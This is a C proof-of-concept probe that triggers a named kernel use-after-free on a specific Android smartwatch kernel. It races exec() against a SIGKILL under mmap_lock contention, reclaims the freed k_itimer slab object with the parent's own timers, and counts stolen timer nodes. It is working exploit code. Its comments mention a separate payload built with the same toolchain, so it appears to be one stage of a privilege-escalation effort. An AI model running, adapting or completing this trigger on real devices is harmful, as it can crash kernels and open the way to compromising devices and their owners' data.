/*
 * CVE-2026-98260 trigger probe for dace (TicWatch Pro 5, 5.15.144-android13).
 *
 * Purpose: answer ONE question -- does exec() in a non-leader thread, when
 * interrupted after de_thread(), leave a freed k_itimer's timerqueue node
 * behind on this kernel?
 *
 * It does NOT spray, does NOT touch cred, does NOT need any kernel address.
 * It is safe to run: worst case it panics the kernel, which we detect via
 * pstore and which is itself the answer.
 *
 * Detection (positive signal, no crash required):
 *   1. child dies after de_thread; parent keeps it a zombie (waitid WNOWAIT)
 *   2. parent creates N timers, one of which should reuse the freed object
 *   3. parent reaps the zombie -> kernel rb_erase()s the node that now belongs
 *      to one of OUR timers, setting its ->head to NULL and unlinking it from
 *      the wrong tree
 *   4. that timer then never fires. Each timer is armed to expire after a
 *      known amount of CPU time; we count the ones that never fired.
 *
 *   fire_missing > 0  => UAF reproduced
 *   fire_missing == 0 => no evidence (reuse may have missed; retry)
 *
 * Build: NDK 27.0.12077973, aarch64, static (same toolchain as the payload).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif

#define VMA_COUNT        50000UL
#define HELPER_STACK     (1UL << 20)
#define HELPERS          3
#define REUSE_TIMERS     124         /* /proc/slabinfo: 124 objects live in this cache */
#define CPU_BURN_NS      (60ULL * 1000 * 1000)   /* 60 ms of thread CPU time */

static atomic_int g_go;
/* Bionic refuses to exec a static arm64 binary whose PT_TLS.p_align < 64
 * ("executable's TLS segment is underaligned"), and lld emits 8 when no TLS
 * object asks for more.  Force the segment to 64. */
__attribute__((used, aligned(64))) static __thread volatile char g_tls_align_pad[64];
static atomic_int g_stop;
static atomic_int g_exec_tid;
static atomic_int g_ready;
static char *g_region;              /* VMA_COUNT pages, all mapping one memfd page */
static size_t g_region_len;

/* Diagnostics shared with the parent.  Without these the probe cannot tell
 * "trigger never reached de_thread()" from "UAF happened but reuse missed". */
struct diag {
	volatile int ready;        /* exec thread armed its timer */
	volatile int saw_esrch;    /* killer observed the TID disappear */
	volatile int kill_ns;      /* when the SIGKILL was sent */
	volatile int exec_errno;   /* execve() returned (== no UAF possible) */
	volatile int helper_passes;/* completed mprotect sweeps */
	volatile int helper_errno; /* first mprotect failure */
	volatile int killer_started;
	volatile int killer_polls;
	volatile int killer_errno;  /* last tgkill errno */
	volatile int killer_tid_seen;
	volatile int stage;         /* how far run_child() got */
	volatile int stage_errno;
	volatile int ready_flag;
};
static struct diag *g_diag;

static long raw_gettid(void) { return syscall(SYS_gettid); }

static void die(const char *m) { perror(m); _exit(1); }

/* ------------------------------------------------------------------ */
/* mmap_lock contention: HELPER processes sharing our mm, mprotect()ing */
/* the whole 50000-VMA range in a loop.                                */
/* ------------------------------------------------------------------ */
static int helper_main(void *arg)
{
	(void)arg;
	/* PROT_NONE <-> PROT_READ flips every VMA, taking mmap_lock for write
	 * 50000 times per pass.  That is what makes the exec'ing thread block
	 * inside mmap_write_lock_killable() long enough for the SIGKILL. */
	while (!atomic_load_explicit(&g_stop, memory_order_relaxed)) {
		/* Safety valve: once the parent that spawned us is gone we are
		 * reparented to init (pid 1).  Never leave a spinner behind on a
		 * watch -- it would eat the battery and look like a hang. */
		if (getppid() == 1)
			break;
		if (mprotect(g_region, g_region_len, PROT_NONE))
			g_diag->helper_errno = errno;
		else if (mprotect(g_region, g_region_len, PROT_READ | PROT_WRITE))
			g_diag->helper_errno = errno;
		else
			g_diag->helper_passes++;
	}
	_exit(0);              /* do not unwind a CLONE_VM clone */
}

static int killer_main(void *arg);

/* CLONE_VM shares the mm (the point of the exercise); NOT CLONE_THREAD, so the
 * child is a sibling process and survives de_thread()'s exclusion of the
 * thread group.  A pthread here is killed by de_thread() before it can act. */
static pid_t spawn_vm(int (*fn)(void *), int arg)
{
	void *stack = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
			   MAP_PRIVATE | MAP_ANONYMOUS | MAP_STACK, -1, 0);
	if (stack == MAP_FAILED)
		return -1;
	return clone(fn, (char *)stack + HELPER_STACK,
		     CLONE_VM | CLONE_FS | SIGCHLD, (void *)(intptr_t)arg);
}

static pid_t spawn_helper(void) { return spawn_vm(helper_main, 0); }

/* ------------------------------------------------------------------ */
/* The exec'ing thread: arms a one-hour CLOCK_THREAD_CPUTIME_ID timer  */
/* and calls execve().  If de_thread() runs, our TID disappears.       */
/* ------------------------------------------------------------------ */
static void *exec_thread(void *arg)
{
	(void)arg;
	sigset_t all;
	struct itimerspec it;
	timer_t t;
	struct sigevent sev;

	sigfillset(&all);
	pthread_sigmask(SIG_BLOCK, &all, NULL);

	memset(&sev, 0, sizeof(sev));
	sev.sigev_notify = SIGEV_NONE;
	if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &t)) {
		g_diag->stage_errno = errno;
		g_diag->ready_flag = -1;
		atomic_store(&g_ready, -1);
		return NULL;
	}
	/* One hour of thread CPU time: never fires on its own.
	 * memset FIRST: tv_nsec left uninitialised makes timer_settime() fail
	 * with EINVAL, which cost one debug cycle here. */
	memset(&it, 0, sizeof(it));
	it.it_value.tv_sec = 3600;
	if (timer_settime(t, 0, &it, NULL)) {
		g_diag->stage_errno = -errno;   /* negative: settime, not create */
		g_diag->ready_flag = -2;
		atomic_store(&g_ready, -1);
		return NULL;
	}

	atomic_store(&g_exec_tid, (int)raw_gettid());
	g_diag->ready = 1;
	atomic_store(&g_ready, 1);

	/* Wait for the parent to say "contention is hot". */
	while (!atomic_load_explicit(&g_go, memory_order_acquire))
		syscall(SYS_futex, &g_go, 0 /*FUTEX_WAIT*/, 0, NULL, NULL, 0);

	char *const argv[] = { (char *)"tprobe", (char *)"--probe-exit", NULL };
	char *const envp[] = { NULL };
	execve("/proc/self/exe", argv, envp);
	/* Reaching here means exec failed BEFORE the point of no return, so no
	 * stale node can exist.  Record why. */
	g_diag->exec_errno = errno;
	atomic_store(&g_ready, -2);
	return NULL;
}

/* Killer: waits until the exec thread's TID can no longer be resolved
 * (== de_thread() already exchanged it), then SIGKILLs the whole group,
 * which makes mmap_write_lock_killable() return -EINTR. */
static int killer_main(void *arg)
{
	int tgid = (int)(intptr_t)arg;
	struct timespec nap = { .tv_nsec = 200000 };

	g_diag->killer_started = 1;

	for (;;) {
		long tid = atomic_load(&g_exec_tid);
		g_diag->killer_polls++;
		g_diag->killer_tid_seen = (int)tid;
		long rc = (tid > 0) ? syscall(SYS_tgkill, tgid, (int)tid, 0) : 0;
		g_diag->killer_errno = (rc < 0) ? errno : 0;
		if (tid > 0 && rc < 0 && errno == ESRCH) {
			struct timespec ts;
			clock_gettime(CLOCK_MONOTONIC, &ts);
			g_diag->kill_ns = (int)(ts.tv_sec * 1000 + ts.tv_nsec / 1000000);
			g_diag->saw_esrch = 1;
			break;
		}
		nanosleep(&nap, NULL);
		if (atomic_load(&g_ready) == -1)
			return 0;
	}
	syscall(SYS_tgkill, tgid, tgid, SIGKILL);
	for (;;)
		pause();
	return 0;
}

/* ------------------------------------------------------------------ */
/* child: set up contention, run exec_thread + killer, then die        */
/* ------------------------------------------------------------------ */
static int run_child(int memfd)
{
	pthread_t et;

	g_region_len = VMA_COUNT * 4096UL;
	g_region = mmap(NULL, g_region_len, PROT_READ | PROT_WRITE,
			MAP_SHARED | MAP_NORESERVE, memfd, 0);
	if (g_region == MAP_FAILED)
		return -1;
	/* Re-map each page as its own VMA. */
	for (unsigned long i = 0; i < VMA_COUNT; i++) {
		void *want = g_region + i * 4096UL;
		void *p = mmap(want, 4096, PROT_READ | PROT_WRITE,
			       MAP_SHARED | MAP_FIXED, memfd, 0);
		if (p == MAP_FAILED) {
			fprintf(stderr, "vma %lu failed (max_map_count?)\n", i);
			return -1;
		}
	}

	for (int i = 0; i < HELPERS; i++)
		if (spawn_helper() < 0) {
			g_diag->stage = 1; g_diag->stage_errno = errno;
			return -1;
		}
	g_diag->stage = 2;
	/* Let the helpers get a full pass in before we start exec. */
	usleep(300000);

	if (pthread_create(&et, NULL, exec_thread, NULL)) {
		g_diag->stage = 3; g_diag->stage_errno = errno;
		return -1;
	}
	while (atomic_load(&g_ready) == 0)
		usleep(1000);
	g_diag->ready_flag = atomic_load(&g_ready);
	if (atomic_load(&g_ready) != 1) {
		g_diag->stage = 4;
		return -1;              /* timer_create/settime failed */
	}
	g_diag->stage = 5;

	int tgid = getpid();
	if (spawn_vm(killer_main, tgid) < 0) {
		g_diag->stage = 6; g_diag->stage_errno = errno;
		return -1;
	}
	g_diag->stage = 7;

	atomic_store_explicit(&g_go, 1, memory_order_release);
	syscall(SYS_futex, &g_go, 1 /*FUTEX_WAKE*/, 0x7fffffff, NULL, NULL, 0);

	/* The killer will SIGKILL the group; if exec somehow succeeds we get
	 * replaced by the new image which exits immediately. */
	for (;;)
		pause();
	return 0;
}

/* ------------------------------------------------------------------ */
/* parent: keep the corpse, reuse the freed object, then reap          */
/* ------------------------------------------------------------------ */
struct probe_timer {
	timer_t t;
	int fired;
};

static struct probe_timer g_pt[REUSE_TIMERS];
static volatile sig_atomic_t g_fired[REUSE_TIMERS];

static void on_timer(int sig, siginfo_t *si, void *uc)
{
	(void)sig; (void)uc;
	int i = (int)(intptr_t)si->si_value.sival_ptr;
	if (i >= 0 && i < REUSE_TIMERS)
		g_fired[i]++;
}

int main(int argc, char **argv)
{
	if (argc > 1 && !strcmp(argv[1], "--probe-exit"))
		_exit(0);

	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[probe] pid=%d vmas=%lu reuse=%d\n", getpid(), VMA_COUNT,
	       REUSE_TIMERS);

	g_diag = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
		      MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (g_diag == MAP_FAILED)
		die("mmap diag");

	int memfd = syscall(SYS_memfd_create, "probe", MFD_CLOEXEC);
	if (memfd < 0)
		die("memfd_create");
	if (ftruncate(memfd, 4096))
		die("ftruncate");

	pid_t child = fork();
	if (child < 0)
		die("fork");
	if (!child)
		_exit(run_child(memfd) ? 1 : 0);

	/* Wait for the child to become a zombie WITHOUT reaping it: the zombie's
	 * task_struct is where the stale timerqueue lives. */
	siginfo_t si;
	for (int i = 0; i < 1200; i++) {
		memset(&si, 0, sizeof(si));
		if (waitid(P_PID, (id_t)child, &si, WEXITED | WNOHANG | WNOWAIT) == 0
		    && si.si_pid == child)
			break;
		usleep(50000);
	}
	if (si.si_pid != child) {
		printf("[probe] child never became a zombie (still running?)\n");
		kill(child, SIGKILL);
		return 2;
	}
	printf("[probe] zombie: esrch=%d exec_errno=%d passes=%d herrno=%d"
	       " | killer started=%d polls=%d tid=%d errno=%d\n",
	       g_diag->saw_esrch, g_diag->exec_errno, g_diag->helper_passes,
	       g_diag->helper_errno, g_diag->killer_started,
	       g_diag->killer_polls, g_diag->killer_tid_seen,
	       g_diag->killer_errno);
	printf("[probe] run_child stage=%d stage_errno=%d ready=%d"
	       " (errno>0 => timer_create failed, <0 => timer_settime)\n",
	       g_diag->stage, g_diag->stage_errno, g_diag->ready_flag);
	if (!g_diag->saw_esrch) {
		printf("[probe] VERDICT: never reached de_thread() -- trigger failed,"
		       " no UAF possible this round\n");
		kill(child, SIGKILL);
		waitpid(child, NULL, 0);
		return 4;
	}

	/* kfree_rcu() frees the k_itimer only after a grace period.  Allocating
	 * the reuse timers immediately would race ahead of the free and miss the
	 * slot entirely -- that is exactly what the first run did. */
	usleep(3000000);   /* PoC uses a 3 s grace: kfree_rcu must actually run */
	/* Churn the per-CPU slab freelist so our next allocations are served from
	 * the partial slab the victim came out of. */
	for (int i = 0; i < 200; i++) {
		timer_t t;
		struct sigevent sev;
		memset(&sev, 0, sizeof(sev));
		sev.sigev_notify = SIGEV_NONE;
		if (!timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &t))
			timer_delete(t);
	}

	/* Reuse the just-freed k_itimer slot with our own timers.  Same slab
	 * cache, freed-then-allocated => LIFO freelist usually hands back the
	 * same object. */
	struct sigaction sa;
	memset(&sa, 0, sizeof(sa));
	sa.sa_sigaction = on_timer;
	sa.sa_flags = SA_SIGINFO;
	sigaction(SIGRTMIN + 4, &sa, NULL);

	for (int i = 0; i < REUSE_TIMERS; i++) {
		struct sigevent sev;
		struct itimerspec its;
		memset(&sev, 0, sizeof(sev));
		sev.sigev_notify = SIGEV_SIGNAL;
		sev.sigev_signo = SIGRTMIN + 4;
		sev.sigev_value.sival_ptr = (void *)(intptr_t)i;
		if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &g_pt[i].t)) {
			printf("[probe] timer_create %d failed: %s\n", i,
			       strerror(errno));
			break;
		}
		memset(&its, 0, sizeof(its));
		its.it_value.tv_nsec = CPU_BURN_NS;
		timer_settime(g_pt[i].t, 0, &its, NULL);
	}

	/* Reap: this is where cleanup_timerqueue() erases the node that now
	 * belongs to one of our timers. */
	printf("[probe] reaping...\n");
	int st = 0;
	waitpid(child, &st, 0);
	printf("[probe] child died %s\n",
	       WIFSIGNALED(st) ? "by signal" : "by exit");
	printf("[probe] reaped; burning CPU so timers expire\n");

	/* Burn CPU: CLOCK_PROCESS_CPUTIME_ID advances with our own runtime. */
	struct timespec t0, now;
	clock_gettime(CLOCK_MONOTONIC, &t0);
	do {
		volatile unsigned long acc = 0;
		for (unsigned long k = 0; k < 2000000; k++)
			acc += k;
		(void)acc;
		clock_gettime(CLOCK_MONOTONIC, &now);
	} while ((now.tv_sec - t0.tv_sec) < 3);

	printf("[probe] diag: esrch=%d exec_errno=%d passes=%d killer=%d polls=%d\n",
	       g_diag->saw_esrch, g_diag->exec_errno, g_diag->helper_passes,
	       g_diag->killer_started, g_diag->killer_polls);

	int fired = 0, missing = 0, multi = 0;
	for (int i = 0; i < REUSE_TIMERS; i++) {
		if (!g_pt[i].t)
			continue;
		if (g_fired[i])
			fired++;
		else
			missing++;
		if (g_fired[i] > 1)
			multi++;
	}
	printf("[probe] fired=%d missing=%d multi=%d\n", fired, missing, multi);
	printf("[probe] VERDICT: %s\n",
	       (missing > 0 || multi > 0)
		       ? "UAF reproduced (a node was stolen)"
		       : "no evidence this round");
	return (missing > 0 || multi > 0) ? 0 : 3;
}
